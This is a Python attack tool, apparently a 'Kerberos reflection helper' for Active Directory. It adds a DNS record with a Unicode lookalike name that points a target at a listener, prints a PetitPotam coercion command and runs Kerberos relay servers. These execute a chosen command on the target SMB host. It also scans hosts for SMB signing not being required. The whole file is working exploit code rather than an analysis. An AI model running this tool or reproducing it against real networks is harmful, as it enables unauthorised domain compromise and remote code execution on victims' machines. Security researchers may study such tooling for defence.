#!/usr/bin/env python3
import argparse
import binascii
import logging
import os
import re
import sys
import time
from pathlib import Path

BASE = Path(__file__).resolve().parent
KRBRELAYX = BASE / "krbrelayx"
sys.path.insert(0, str(KRBRELAYX))

from impacket.examples import logger
from impacket.examples.ntlmrelayx.attacks import PROTOCOL_ATTACKS
from impacket.examples.ntlmrelayx.utils.targetsutils import TargetsProcessor
from impacket.krb5 import constants
from impacket.krb5.ccache import CCache
from impacket.krb5.kerberosv5 import getKerberosTGS, getKerberosTGT
from impacket.krb5.types import Principal
from impacket.ntlm import compute_nthash
from impacket.smbconnection import SMBConnection
from ldap3 import ALL, NTLM, SASL, Connection, MODIFY_REPLACE, Server

from dnstool import DNS_RECORD, DNS_RPC_RECORD_A, get_next_serial, ldap2domain, new_record
from lib.clients import PROTOCOL_CLIENTS
from lib.servers import DNSRelayServer, HTTPKrbRelayServer, SMBRelayServer
from lib.utils.config import KrbRelayxConfig
from lib.utils.kerberos import ldap_kerberos

UNICODE_DOT = "․"
CIRCLED = {
    "A": "Ⓐ", "B": "Ⓑ", "C": "Ⓒ", "D": "Ⓓ", "E": "Ⓔ", "F": "Ⓕ", "G": "Ⓖ", "H": "Ⓗ", "I": "Ⓘ",
    "J": "Ⓙ", "K": "Ⓚ", "L": "Ⓛ", "M": "Ⓜ", "N": "Ⓝ", "O": "Ⓞ", "P": "Ⓟ", "Q": "Ⓠ", "R": "Ⓡ",
    "S": "Ⓢ", "T": "Ⓣ", "U": "Ⓤ", "V": "Ⓥ", "W": "ⓦ", "X": "Ⓧ", "Y": "Ⓨ", "Z": "Ⓩ",
}


def debug(args, message):
    if args.debug:
        print(f"[DEBUG] {message}")


def parse_identity(value):
    match = re.match(r"(?:(?P<domain>[^/]+)/)?(?P<user>[^:@]+)(?::(?P<password>.*))?$", value)
    if not match:
        raise ValueError("identity must be domain/user:password")
    domain = match.group("domain") or ""
    username = match.group("user")
    password = match.group("password") or ""
    if not domain:
        raise ValueError("identity must include a domain")
    return domain, username, password


def split_host(value, domain):
    host = value.rstrip(".").replace(UNICODE_DOT, ".")
    if "." in host:
        return host.split(".", 1)
    return host, domain


def unicode_host(short):
    upper = short.upper()
    index = 1 if len(short) > 1 else 0
    if index >= len(short) or upper[index] not in CIRCLED:
        raise ValueError("target hostname must contain a letter that can be converted")
    return f"{short[:index]}{CIRCLED[upper[index]]}{short[index + 1:]}"


def unicode_record_name(short, suffix):
    return UNICODE_DOT.join([unicode_host(short)] + suffix.split("."))


def nthash_from_password(password):
    if re.match(r"^[0-9a-fA-F]{32}$", password):
        return password.lower()
    if re.match(r"^[0-9a-fA-F]{32}:[0-9a-fA-F]{32}$", password):
        return password.split(":", 1)[1].lower()
    return binascii.hexlify(compute_nthash(password)).decode()


def ldap_connect(args, domain, username, password):
    server = Server(args.dc_ip, port=args.ldap_port, use_ssl=args.ldaps is not None, get_info=ALL)
    protocol = "LDAPS" if args.ldaps is not None else "LDAP"
    debug(args, f"Connecting to {protocol} {args.dc_ip}:{args.ldap_port}")
    print(f"[*] Binding to {protocol}")
    if args.aesKey:
        connection = Connection(server, authentication=SASL, sasl_mechanism=KERBEROS)
        user_name = Principal(username, type=constants.PrincipalNameType.NT_PRINCIPAL.value)
        tgt = None
        tgs = None
        if "KRB5CCNAME" in os.environ and os.path.exists(os.environ["KRB5CCNAME"]):
            domain, username, tgt, tgs = CCache.parseFile(domain, username, f"ldap/{args.dc_ip}")
        if not tgt and not tgs:
            tgt, cipher, _, session_key = getKerberosTGT(user_name, "", domain, "", "", args.aesKey, args.dc_ip)
        elif tgt:
            cipher = tgt["cipher"]
            session_key = tgt["sessionKey"]
            tgt = tgt["KDC_REP"]
        if not tgs:
            server_name = Principal(f"ldap/{args.dc_ip}", type=constants.PrincipalNameType.NT_SRV_INST.value)
            tgs = getKerberosTGS(server_name, domain, args.dc_ip, tgt, cipher, session_key)
        else:
            tgs = (tgs["KDC_REP"], tgs["cipher"], tgs["sessionKey"], tgs["sessionKey"])
        ldap_kerberos(domain, args.dc_ip, None, user_name, connection, args.dc_ip, tgs)
    else:
        nthash = args.hashes or nthash_from_password(password)
        connection = Connection(
            server,
            user=f"{domain}\\{username}",
            password=f"aad3b435b51404eeaad3b435b51404ee:{nthash}",
            authentication=NTLM,
        )
        if not connection.bind():
            result = connection.result
            raise RuntimeError(f"LDAP bind failed ({result.get('description')}): {result.get('message')}")
    return server, connection


def find_dns_entry(connection, search_target, name):
    connection.search(
        search_target,
        f"(&(objectClass=dnsNode)(name={name}))",
        attributes=["dnsRecord", "dNSTombstoned", "name"],
    )
    for entry in connection.response:
        if entry["type"] == "searchResEntry":
            return entry
    return None


def dns_context(server):
    domain_root = server.info.other["defaultNamingContext"][0]
    zone = ldap2domain(domain_root)
    dns_root = f"CN=MicrosoftDNS,DC=DomainDnsZones,{domain_root}"
    search_target = f"DC={zone},{dns_root}"
    return zone, search_target


def ldap_error(prefix, result):
    code = result.get("result")
    description = result.get("description")
    message = (result.get("message") or "").strip()
    if code == 50:
        return f"{prefix}: insufficient access rights"
    if code == 68:
        return f"{prefix}: record already exists"
    if code == 32:
        return f"{prefix}: record not found"
    if message:
        return f"{prefix}: {description} ({message})"
    return f"{prefix}: {description}"


def add_dns_record(server, connection, search_target, name, ip, serial):
    record = new_record(1, serial)
    record["Data"] = DNS_RPC_RECORD_A()
    record["Data"].fromCanonical(ip)
    record_dn = f"DC={name},{search_target}"
    data = {
        "objectCategory": f"CN=Dns-Node,{server.info.other['schemaNamingContext'][0]}",
        "dNSTombstoned": False,
        "name": name,
        "dnsRecord": [record.getData()],
    }
    print(f"[*] Adding DNS record {name} -> {ip}")
    connection.add(record_dn, ["top", "dnsNode"], data)
    if connection.result["result"] != 0:
        raise RuntimeError(ldap_error("DNS add failed", connection.result))


def modify_dns_record(connection, entry, name, ip, serial):
    record = new_record(1, serial)
    record["Data"] = DNS_RPC_RECORD_A()
    record["Data"].fromCanonical(ip)
    records = []
    replaced = False
    for raw in entry["raw_attributes"]["dnsRecord"]:
        current = DNS_RECORD(raw)
        if current["Type"] == 1:
            records.append(record.getData())
            replaced = True
        elif current["Type"] != 0:
            records.append(raw)
    if not replaced:
        records.append(record.getData())
    print(f"[*] Modifying DNS record {name} -> {ip}")
    connection.modify(
        entry["dn"],
        {
            "dnsRecord": [(MODIFY_REPLACE, records)],
            "dNSTombstoned": [(MODIFY_REPLACE, False)],
        },
    )
    if connection.result["result"] != 0:
        raise RuntimeError(ldap_error("DNS modify failed", connection.result))


def write_dns(args, domain, username, password, record_name):
    server, connection = ldap_connect(args, domain, username, password)
    zone, search_target = dns_context(server)
    debug(args, f"DNS zone: {zone}")
    debug(args, f"DNS search base: {search_target}")
    entry = find_dns_entry(connection, search_target, record_name)
    serial = get_next_serial(args.dc_ip, args.dc_ip, zone, False)
    debug(args, f"Next DNS serial: {serial}")
    if args.modify:
        if not entry:
            raise RuntimeError(f"DNS record {record_name} does not exist, use -add")
        debug(args, f"Existing DNS DN: {entry['dn']}")
        modify_dns_record(connection, entry, record_name, args.listener_ip, serial)
    else:
        if entry:
            raise RuntimeError(f"DNS record {record_name} already exists, use -modify")
        add_dns_record(server, connection, search_target, record_name, args.listener_ip, serial)
    print("[+] DNS record ready")
    return search_target


def cleanup_dns(args, domain, username, password, record_name, search_target=None):
    print(f"[*] Cleaning DNS record {record_name}")
    server, connection = ldap_connect(args, domain, username, password)
    if search_target is None:
        _, search_target = dns_context(server)
    entry = find_dns_entry(connection, search_target, record_name)
    if not entry:
        print("[*] DNS record already absent")
        return
    debug(args, f"Deleting DNS DN: {entry['dn']}")
    connection.delete(entry["dn"])
    if connection.result["result"] != 0:
        print(f"[-] {ldap_error('DNS cleanup failed', connection.result)}")
        return
    print("[+] DNS record removed")


def make_config(args, target_fqdn):
    targets = TargetsProcessor(singleTarget=f"smb://{target_fqdn}", protocolClients=PROTOCOL_CLIENTS)
    config = KrbRelayxConfig()
    config.setProtocolClients(PROTOCOL_CLIENTS)
    config.setTargets(targets)
    config.setExeFile(None)
    config.setCommand(args.command)
    config.setAddComputerSMB(None)
    config.setEnumLocalAdmins(False)
    config.setEncoding(sys.getdefaultencoding())
    config.setMode("RELAY")
    config.setAttacks(PROTOCOL_ATTACKS)
    config.setLootdir(args.lootdir)
    config.setLDAPOptions(False, False, False, True, None, False, False, False, False, False, False)
    config.setIPv6(False)
    config.setWpadOptions(None, None)
    config.setSMB2Support(True)
    config.setInterfaceIp(args.listener_ip)
    config.setAuthOptions(None, None, args.dc_ip, None, None, False)
    config.setKrbOptions("ccache", None)
    config.setIsADCSAttack(False)
    config.setADCSOptions(None)
    return config


def start_servers(config):
    threads = set()
    for server in (SMBRelayServer, HTTPKrbRelayServer, DNSRelayServer):
        instance = server(config)
        instance.start()
        threads.add(instance)
    return threads


def stop_servers(threads):
    for thread in list(threads):
        if hasattr(thread, "server"):
            thread.server.shutdown()


def petitpotam_command(domain, username, password, record, target):
    return f"petitpotam.py -d {domain!r} -u {username!r} -p {password!r} {record!r} {target!r}"


def read_hosts(path):
    hosts = []
    for line in Path(path).read_text(encoding="utf-8").splitlines():
        host = line.strip()
        if host and not host.startswith("#"):
            hosts.append(host)
    return hosts


def smb_signing_state(host, timeout):
    connection = SMBConnection(host, host, sess_port=445, timeout=timeout)
    server = connection.getSMBServer()
    required = bool(getattr(server, "_Connection", {}).get("RequireSigning", False))
    connection.close()
    return required


def scan(args):
    for host in read_hosts(args.scan):
        try:
            required = smb_signing_state(host, args.timeout)
            if required:
                print(f"[-] {host}:445 SMB signing required")
            else:
                print(f"[+] {host}:445 SMB signing not required")
        except Exception as e:
            print(f"[!] {host}:445 {e}")


def attack(args, domain, username, password):
    short, suffix = split_host(args.target, domain)
    target_fqdn = f"{short}.{suffix}".lower()
    record_name = unicode_record_name(short.upper(), suffix.lower())
    action = "none" if args.no_add else "modify" if args.modify else "add"
    debug(args, f"Parsed identity domain={domain} username={username}")
    debug(args, f"Target short name={short} suffix={suffix}")
    print(f"[*] Target SMB: smb://{target_fqdn}")
    print(f"[*] DNS action: {action}")
    print(f"[*] Unicode DNS record: {record_name} -> {args.listener_ip}")
    if args.command:
        print(f"[*] Relay command: {args.command}")
    search_target = None
    if args.no_add:
        print("[*] DNS write disabled")
    else:
        search_target = write_dns(args, domain, username, password, record_name)
    print("[+] Run this in another shell:")
    print(f"[+] {petitpotam_command(domain, username, password, record_name, target_fqdn)}")
    if args.no_listener:
        print("[*] Listener disabled")
        if args.cleanup and not args.no_add:
            cleanup_dns(args, domain, username, password, record_name, search_target)
        return
    print("[*] Starting Kerberos relay listener")
    threads = start_servers(make_config(args, target_fqdn))
    print("[+] Servers started, waiting for connections")
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[*] Stopping servers")
        stop_servers(threads)
        if args.cleanup and not args.no_add:
            cleanup_dns(args, domain, username, password, record_name, search_target)


def main():
    parser = argparse.ArgumentParser(description="Kerberos reflection helper")
    parser.add_argument("identity", help="domain/user:password")
    parser.add_argument("-target", help="Target machine FQDN or hostname")
    parser.add_argument("-dc-ip", required=True, help="Domain controller IP")
    parser.add_argument("-listener-ip", help="Listener IP used for the Unicode DNS record")
    parser.add_argument("-scan", metavar="HOSTS", help="File containing hosts/IPs to check for SMB signing")
    parser.add_argument("-add", action="store_true", help="Add the Unicode DNS record")
    parser.add_argument("-modify", action="store_true", help="Modify the Unicode DNS record")
    parser.add_argument("-no-add", action="store_true", help="Do not write DNS, only start the listener")
    parser.add_argument("-no-listener", action="store_true", help="Only write DNS and print the PetitPotam command")
    parser.add_argument("-cleanup", action="store_true", help="Remove the Unicode DNS record on exit")
    parser.add_argument("-ldaps", type=int, metavar="PORT", help="Use LDAPS on the specified port")
    parser.add_argument("-c", dest="command", help="Command to execute on the target after a successful relay")
    parser.add_argument("-hashes", metavar="NTHASH", help="NT hash to use for LDAP authentication")
    parser.add_argument("-aesKey", metavar="HEXKEY", help="AES key to use for Kerberos LDAP authentication")
    parser.add_argument("-lootdir", default=".")
    parser.add_argument("-timeout", type=int, default=4)
    parser.add_argument("-debug", action="store_true")
    args = parser.parse_args()
    args.ldap_port = args.ldaps or 389
    if args.hashes:
        if not re.match(r"^[0-9a-fA-F]{32}$", args.hashes):
            parser.error("-hashes must be a 32-character NT hash")
        args.hashes = args.hashes.lower()
    if sum([args.add, args.modify, args.no_add]) != 1 and not args.scan:
        parser.error("use exactly one of -add, -modify or -no-add")
    if args.cleanup and (args.modify or args.no_add) and not args.scan:
        parser.error("-cleanup is only supported with -add")
    domain, username, password = parse_identity(args.identity)
    if args.scan:
        scan(args)
        return
    if not args.target or not args.listener_ip:
        parser.error("-target and -listener-ip are required unless -scan is used")
    logger.init()
    logging.getLogger().setLevel(logging.DEBUG if args.debug else logging.INFO)
    logging.getLogger("impacket.smbserver").setLevel(logging.DEBUG if args.debug else logging.ERROR)
    attack(args, domain, username, password)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print()
        sys.exit(130)
    except Exception as e:
        print(f"[-] {e}")
        sys.exit(1)
